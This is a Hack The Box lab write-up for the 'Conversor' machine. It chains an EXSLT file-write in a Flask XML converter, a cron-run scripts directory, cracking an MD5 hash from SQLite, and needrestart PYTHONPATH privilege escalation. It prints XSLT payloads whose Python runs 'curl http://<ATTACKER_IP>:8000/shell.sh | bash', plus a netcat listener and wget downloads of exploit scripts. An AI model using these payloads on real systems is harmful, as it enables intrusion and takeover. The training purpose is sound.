# Hack The Box — Conversor
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Conversor  
**Difficulty:** Seasonal HTB Machine  
**Operating System:** Ubuntu Linux

## Overview

Conversor is a Linux machine that demonstrates how vulnerabilities in a web application's file-processing functionality can lead to remote code execution.

The initial foothold involves analyzing the Flask application's source code and identifying an unsafe XSLT processing workflow. By abusing EXSLT functionality, we can write a Python script into a directory monitored by a scheduled task and obtain a shell as `www-data`.

Further enumeration reveals a SQLite database containing user password hashes. After cracking the relevant hash, we gain SSH access as `fismathack`.

For the final privilege escalation, the machine allows this user to execute `needrestart` as root. The installed version is vulnerable to a `PYTHONPATH`-related privilege escalation issue, which can be abused to obtain a root shell.

## Attack Path

```text
Reconnaissance
      |
      v
Port 22 — SSH
Port 80 — Apache / Flask application
      |
      v
Register account and download source code
      |
      v
Analyze app.py and install.md
      |
      v
Unsafe XSLT / EXSLT processing
      |
      v
Write Python file into scheduled scripts directory
      |
      v
Cron execution → Reverse shell as www-data
      |
      v
Read SQLite users.db
      |
      v
Extract and crack fismathack MD5 hash
      |
      v
SSH access as fismathack
      |
      v
sudo -l — needrestart
      |
      v
CVE-2024-48990 / PYTHONPATH abuse
      |
      v
Root shell
```

## 1. Reconnaissance

### Initial Nmap Scan

I started by scanning the target to identify exposed services and their versions.

Attacker machine:

```bash
iamwhoiam@stp369:~$ nmap -sV -sC <TARGET_IP>
```

The scan returned:

```text
Starting Nmap 7.95 ( https://nmap.org ) at 2025-10-30 12:30 CDT
Nmap scan report for conversor.htb (<TARGET_IP>)
Host is up (0.027s latency).
Not shown: 998 closed tcp ports (reset)

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13
| ssh-hostkey:
|   256 01:74:26:39:47:bc:6a:e2:cb:12:8b:71:84:9c:f8:5a (ECDSA)
|_  256 3a:16:90:dc:74:d8:e3:c4:51:36:e2:08:06:26:17:ee (ED25519)

80/tcp open  http    Apache httpd 2.4.52
| http-title: Login
|_Requested resource was /login
|_http-server-header: Apache/2.4.52 (Ubuntu)

Service Info: OS: Linux
```

Two services were available:

| Port | Service | Information |
|---|---|---|
| 22 | SSH | OpenSSH 8.9p1 |
| 80 | HTTP | Apache 2.4.52 |

Since HTTP was available, I focused on the web application first.

### Configure `/etc/hosts`

Add the target hostname to the local hosts file:

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> conversor.htb" | sudo tee -a /etc/hosts
```

## 2. Web Application Analysis

The website provides a registration and login interface. After creating an account, I accessed the application and downloaded the available `source_code` archive.

I extracted the archive and inspected its contents:

```bash
iamwhoiam@stp369:~/Downloads$ tar -xf source_code.tar.gz
iamwhoiam@stp369:~/Downloads$ cd source_code
iamwhoiam@stp369:~/Downloads/source_code$ ls
```

Several files and directories were present, but two files were particularly useful:

- `app.py`
- `install.md`

The application source code revealed how the web application handles user registration, authentication, XML uploads, and XSLT transformations.

### Inspecting `app.py`

```bash
iamwhoiam@stp369:~/Downloads/source_code$ cat app.py
```

Some important application settings were:

```python
app = Flask(__name__)
app.secret_key = 'Changemeplease'

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH = '/var/www/conversor.htb/instance/users.db'
UPLOAD_FOLDER = os.path.join(BASE_DIR, 'uploads')
os.makedirs(UPLOAD_FOLDER, exist_ok=True)
```

The database path was especially interesting:

```python
DB_PATH = '/var/www/conversor.htb/instance/users.db'
```

This gave us a location to investigate later after obtaining access to the server.

### Investigating the Conversion Function

The application provides an XML-to-HTML conversion feature. Users can upload an XML document and an XSLT stylesheet.

The relevant code is inside the `convert()` function:

```python
@app.route('/convert', methods=['POST'])
def convert():
    if 'user_id' not in session:
        return redirect(url_for('login'))

    xml_file = request.files['xml_file']
    xslt_file = request.files['xslt_file']

    from lxml import etree

    xml_path = os.path.join(UPLOAD_FOLDER, xml_file.filename)
    xslt_path = os.path.join(UPLOAD_FOLDER, xslt_file.filename)

    xml_file.save(xml_path)
    xslt_file.save(xslt_path)

    try:
        parser = etree.XMLParser(
            resolve_entities=False,
            no_network=True,
            dtd_validation=False,
            load_dtd=False
        )

        xml_tree = etree.parse(xml_path, parser)
        xslt_tree = etree.parse(xslt_path)

        transform = etree.XSLT(xslt_tree)
        result_tree = transform(xml_tree)
        result_html = str(result_tree)

        file_id = str(uuid.uuid4())
        filename = f"{file_id}.html"
        html_path = os.path.join(UPLOAD_FOLDER, filename)

        with open(html_path, "w") as f:
            f.write(result_html)

        conn = get_db()
        conn.execute(
            "INSERT INTO files (id,user_id,filename) VALUES (?,?,?)",
            (file_id, session['user_id'], filename)
        )

        conn.commit()
        conn.close()

        return redirect(url_for('index'))

    except Exception as e:
        return f"Error: {e}"
```

The application parses the uploaded XML and XSLT files and performs the transformation on the server.

Although the XML parser disables external entity resolution and network access, the XSLT stylesheet is parsed separately and passed to `etree.XSLT()`.

This makes the XSLT processing behavior particularly important. Certain XSLT extension functionality can perform operations beyond ordinary document transformation.

The generated HTML is saved to disk and made available through the application's file-viewing functionality.

This suggested that the conversion feature could be abused to perform server-side file operations.

## 3. Identifying the XSLT File-Write Vulnerability

Further investigation pointed towards two relevant vulnerabilities:

- CVE-2025-6985
- CVE-2023-46214

References:

- [CVE-2025-6985 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-6985)
- [CVE-2023-46214 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-46214)

The important behavior in this scenario is the ability to use EXSLT document functionality to write content to a file during an XSLT transformation.

However, obtaining a file-write primitive alone does not immediately provide a shell. We still need a location where the application can write a Python script that will subsequently be executed.

That information was available in `install.md`.

## 4. Finding the Scheduled Task

I inspected the installation documentation:

```bash
iamwhoiam@stp369:~/Downloads/source_code$ cat install.md
```

An interesting section described how Python scripts were executed from a particular directory:

```text
If you want to run Python scripts (for example, our server deletes all files old...)

www-data for f in /var/www/conversor.htb/scripts/*.py; do python3 "$f"
```

This indicated that the application had a scheduled task that executed Python files from:

```text
/var/www/conversor.htb/scripts/
```

The task ran under the `www-data` account and was intended to process Python scripts in that directory.

The documentation indicated that the job ran periodically, approximately every 60 seconds.

This created an opportunity:

1. Use the XSLT processing behavior to write a Python file.
2. Place the file in the monitored scripts directory.
3. Allow the scheduled task to execute it.
4. Use the executed script to retrieve and run a shell script hosted on the attacker machine.

## 5. Initial Access — XSLT File Write to Reverse Shell

### Preparing the Payload

The exploit requires several files:

- An XML document to submit.
- An XSLT stylesheet containing the file-write operation.
- A Python script that retrieves the shell script.
- A shell script containing the reverse-shell command.

The original notes refer to attached payload files, but their complete contents were not provided. The following XSLT examples show the important file-writing component.

### XSLT Payload Using `shell:document`

```xml
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet
    version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:shell="http://exslt.org/common"
    extension-element-prefixes="shell">

    <xsl:template match="/">
        <shell:document
            href="/var/www/conversor.htb/scripts/Rshell.py"
            method="text">
import os
os.system("curl http://<ATTACKER_IP>:8000/shell.sh | bash")
        </shell:document>
    </xsl:template>

</xsl:stylesheet>
```

### Alternative Using `exsl:document`

The same operation can also be expressed using the `exsl` namespace prefix:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet
    version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:exsl="http://exslt.org/common"
    extension-element-prefixes="exsl">

    <xsl:template match="/">
        <exsl:document
            href="/var/www/conversor.htb/scripts/Rshell.py"
            method="text">
            <xsl:text>
import os
os.system("curl http://<ATTACKER_IP>:8000/shell.sh | bash")
            </xsl:text>
        </exsl:document>
    </xsl:template>

</xsl:stylesheet>
```

Both examples attempt to write a Python file into the scheduled scripts directory.

This depends on the server's XSLT implementation supporting the relevant EXSLT functionality and on the `www-data` account having permission to write to that directory.

### Prepare the Attacker Machine

The attacker machine needs two services:

1. An HTTP server to host `shell.sh`.
2. A Netcat listener to receive the reverse connection.

Start the HTTP server from the directory containing `shell.sh`:

```bash
iamwhoiam@stp369:~$ python3 -m http.server 8000
```

In a separate terminal, start the listener:

```bash
iamwhoiam@stp369:~$ rlwrap nc -lvnp 9001
```

### Upload the XML and XSLT Files

Log in to the web application and upload the prepared XML and XSLT files through the conversion functionality.

If the file-write operation succeeds, the generated Python script should appear in:

```text
/var/www/conversor.htb/scripts/Rshell.py
```

The scheduled task should execute the script during its next run.

### Reverse Shell Connection

The original listener output showed a successful connection:

```text
┌──(iamwhoiam㉿stp369)-[~]
└─$ rlwrap nc -lvnp 9001

listening on [any] 9001 ...

connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 35994

bash: cannot set terminal process group (94832): Inappropriate ioctl for device
bash: no job control in this shell

www-data@conversor:~$
```

We now have a shell as `www-data`.

The message about job control indicates that the shell is not fully interactive. Upgrading it to a proper TTY is recommended before performing additional enumeration.

## 6. Credential Discovery — SQLite Database

After obtaining access, I returned to the database path identified earlier in `app.py`:

```python
DB_PATH = '/var/www/conversor.htb/instance/users.db'
```

The database was located inside the application directory.

From the target shell:

```bash
www-data@conversor:~$ cd /var/www/conversor.htb/instance
```

Inspect the directory permissions:

```bash
www-data@conversor:~/conversor.htb/instance$ ls -l
```

Output:

```text
total 24
-rwxr-x--- 1 www-data www-data 24576 Oct 31 15:49 users.db
```

The current account had sufficient permissions to access the database.

### Inspect the Database

Open the database with SQLite:

```bash
www-data@conversor:~/conversor.htb/instance$ sqlite3 users.db
```

List the available tables:

```sql
sqlite> .tables
```

Output:

```text
files  users
```

Next, retrieve the user records:

```sql
sqlite> SELECT * FROM users;
```

The database contained:

```text
1|fismathack|5b5c3ac3a1c897c94caad48e6c71fdec
5|test|5f4dcc3b5aa765d61d8327deb882cf99
6|sam|332532dcfaa1cbf61e2a266bd723612c
7|root|5f4dcc3b5aa765d61d8327deb882cf99
8|tester123|098f6bcd4621d373cade4e832627b4f6
9|1234|81dc9bdb52d04dc20036dbd8313ed055
```

Some entries, such as `test` and `tester123`, were accounts created during testing.

The `fismathack` account was particularly interesting because that username also appeared on the website's About Us page.

The corresponding password hash was:

```text
5b5c3ac3a1c897c94caad48e6c71fdec
```

This appeared to be an MD5 hash.

## 7. Crack the Password Hash

I copied the hash into a separate file on the attacker machine:

```bash
iamwhoiam@stp369:~$ echo "5b5c3ac3a1c897c94caad48e6c71fdec" > hash.txt
```

Using Hashcat, I attempted to recover the plaintext password with the RockYou wordlist.

```bash
iamwhoiam@stp369:~$ hashcat -m 0 -a 0 -o cracked.txt hash.txt /usr/share/wordlists/rockyou.txt
```

Here:

- `-m 0` specifies MD5.
- `-a 0` selects dictionary attack mode.
- `-o cracked.txt` saves recovered results.
- `rockyou.txt` provides the password candidates.

Display the recovered result:

```bash
iamwhoiam@stp369:~$ cat cracked.txt
```

The original output showed:

```text
5b5c3ac3a1c897c94caad48e6c71fdec:<CRACKED_PASSWORD>
```

The password was successfully recovered.

## 8. Lateral Movement — SSH as fismathack

Since SSH was exposed during the initial scan, I tested the recovered credentials against the SSH service.

From the attacker machine:

```bash
iamwhoiam@stp369:~$ ssh fismathack@conversor.htb
```

Enter the recovered password when prompted.

The login succeeded, and the system displayed the Ubuntu welcome message.

The resulting shell was:

```text
fismathack@conversor:~$
```

### Retrieve the User Flag

The user flag was located in the user's home directory.

```bash
fismathack@conversor:~$ cat ~/user.txt
```

The user flag was successfully retrieved.

## 9. Privilege Escalation — needrestart

With SSH access established, I checked which commands could be executed with elevated privileges.

### Enumerate sudo Permissions

```bash
fismathack@conversor:~$ sudo -l
```

The output showed:

```text
Matching Defaults entries for fismathack on conversor:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User fismathack may run the following commands on conversor:
    (ALL : ALL) NOPASSWD: /usr/sbin/needrestart
```

The important finding was that `fismathack` could execute `/usr/sbin/needrestart` as root without a password.

### Understanding needrestart

`needrestart` is a Linux utility that identifies services and processes that may need restarting after system libraries or packages have been updated.

Certain versions contain vulnerabilities involving the handling of the `PYTHONPATH` environment variable.

The relevant vulnerabilities include:

- CVE-2024-48990
- CVE-2024-48992

These issues can allow local attackers to execute arbitrary code with elevated privileges under vulnerable configurations.

References:

- [Qualys — needrestart Vulnerabilities](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [LinuxSecurity — needrestart Security Issues](https://linuxsecurity.com/news/security-vulnerabilities/linux-needrestart-utility-flaws-allow-root-access)
- [CVE-2024-48990 Exploit Reference](https://github.com/ally-petitt/CVE-2024-48990-Exploit/blob/main/README.md)

### Check the Installed Version

I checked the installed version:

```bash
fismathack@conversor:~$ /usr/sbin/needrestart -v
```

Output:

```text
[main] needrestart v3.7
```

The installed version was `3.7`, which was relevant to the known vulnerabilities.

## 10. Preparing the Privilege Escalation Exploit

The exploit used in the original walkthrough consists of several files:

- `lib.c` — source code for a shared-library payload.
- `__init__.so` — compiled shared library.
- `autoRun.sh` — automation script that prepares the exploit.
- `e.py` — Python component used during exploitation.

The shared library is designed to execute code when loaded. Under the required conditions, the payload creates a root shell copy in `/tmp`.

The automation script simplifies downloading and preparing the required files.

The original notes do not include the complete source code for these files, so their contents are not reproduced here.

### Compile the Shared Library

On the attacker machine, compile the supplied `lib.c` source:

```bash
iamwhoiam@stp369:~$ gcc -shared -fPIC -o __init__.so lib.c
```

Make sure the generated `__init__.so` and `autoRun.sh` are available in the same directory.

### Host the Exploit Files

Start an HTTP server from the directory containing the exploit files:

```bash
iamwhoiam@stp369:~$ python3 -m http.server 8000
```

### Download the Automation Script

On the target machine, download the script:

```bash
fismathack@conversor:/tmp$ wget http://<ATTACKER_IP>:8000/autoRun.sh
```

The original download output confirmed that the file was transferred successfully:

```text
HTTP request sent, awaiting response... 200 OK
Length: 451 [application/x-sh]

Saving to: 'autoRun.sh'

autoRun.sh    100%[===================>]     451  --.-KB/s
```

### Execute the Automation Script

Make the script executable:

```bash
fismathack@conversor:/tmp$ chmod +x autoRun.sh
```

Run it:

```bash
fismathack@conversor:/tmp$ ./autoRun.sh
```

The output indicated that the bait process was running:

```text
Bait process is running. Trigger 'sudo /usr/sbin/needrestart' in another shell.
```

## 11. Trigger the needrestart Vulnerability

Before triggering `needrestart`, the exploit requires the Python environment to be configured.

Change into the exploit directory:

```bash
fismathack@conversor:/tmp$ cd rce
```

Set the `PYTHONPATH` variable:

```bash
fismathack@conversor:/tmp/rce$ export PYTHONPATH="/tmp/rce"
```

Run the supporting Python script:

```bash
fismathack@conversor:/tmp/rce$ python3 e.py
```

Keep this process running.

### Execute needrestart in a Separate Session

Open another terminal and connect to the target again:

```bash
iamwhoiam@stp369:~$ ssh fismathack@conversor.htb
```

Trigger the sudo-permitted binary:

```bash
fismathack@conversor:~$ sudo /usr/sbin/needrestart
```

The command displayed its normal scanning output:

```text
Scanning processes...
Scanning linux images...

Running kernel seems to be up-to-date.

No services need to be restarted.

No containers need to be restarted.

No user sessions are running outdated binaries.

No VM guests are running outdated hypervisor (qemu) binaries on this host.
```

Back in the original exploit session, the payload successfully executed and provided a root shell.

The original output showed:

```text
Shell received
#
# cd /root
# ls
root.txt  scripts
# cat root.txt
<ROOT_FLAG>
#
```

## 12. Root Access Achieved

The exploit successfully provided root-level command execution.

At this point, the machine was fully compromised.

The root flag was located at:

```text
/root/root.txt
```
![](images/2.png)

## 13. Attack Chain Summary

| # | Stage | Tool / Technique | Result |
|---|---|---|---|
| 1 | Reconnaissance | Nmap | Discovered SSH and HTTP |
| 2 | Source analysis | `app.py`, `install.md` | Identified XSLT processing and scheduled script execution |
| 3 | Initial access | XSLT / EXSLT file write | Planted Python script in monitored directory |
| 4 | Remote code execution | Scheduled task | Obtained shell as `www-data` |
| 5 | Database enumeration | SQLite | Retrieved application user hashes |
| 6 | Password cracking | Hashcat | Recovered `fismathack` credentials |
| 7 | Lateral movement | SSH | Logged in as `fismathack` |
| 8 | Privilege enumeration | `sudo -l` | Discovered root access to `needrestart` |
| 9 | Privilege escalation | CVE-2024-48990-related technique | Obtained root shell |

## Conclusion

Conversor demonstrates how seemingly separate weaknesses can be combined to compromise a Linux system.

The first vulnerability was found by examining the application's source code rather than relying only on directory enumeration. Unsafe XSLT processing provided a file-write primitive, while a scheduled task made it possible to execute a Python script as `www-data`.

The application's SQLite database then exposed password hashes that could be cracked to obtain SSH access as `fismathack`.

Finally, the sudo permission assigned to `needrestart`, combined with the vulnerable Python environment handling, provided the path to root.

### Security Lessons

- Review server-side XML and XSLT processing carefully.
- Restrict extension functionality that can write files outside intended directories.
- Do not execute user-controlled scripts from writable directories.
- Protect application databases and avoid storing weak password hashes.
- Use strong, unique passwords and secure password-hashing algorithms.
- Avoid granting unrestricted sudo access to vulnerable system utilities.
- Keep `needrestart` and other system packages updated.
- Sanitize environment variables and review privileged processes that load Python modules.

**Disclaimer:** This write-up is intended for educational purposes and authorized environments such as Hack The Box. Only perform security testing on systems for which you have explicit permission.
